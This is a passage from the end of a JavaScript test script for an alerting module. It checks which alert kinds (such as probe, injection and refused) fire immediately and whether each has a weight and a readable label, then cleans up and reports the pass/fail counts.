        && Object.values(alerts.KINDS).filter(k => k.serious).every(k => k.now === true)
        && alerts.KINDS.probe.now === false && alerts.KINDS.injection.now === false && alerts.KINDS.refused.now === false);
      ok('every kind has a weight and a label a director can read', Object.values(alerts.KINDS).every(k => k.weight >= 1 && typeof k.serious === 'boolean' && k.label.length > 20));
    }
  } catch (err) {
    loud();
    fail++;
    console.log(`  ✗ the check itself failed: ${err.stack || err.message}`);
  } finally {
    loud();
    if (srv) srv.close();
    fs.rmSync(dir, { recursive: true, force: true });
    await db.end().catch(() => {});
  }
  console.log(`\n${pass} passed, ${fail} failed`);
  process.exit(fail ? 1 : 0);
})();
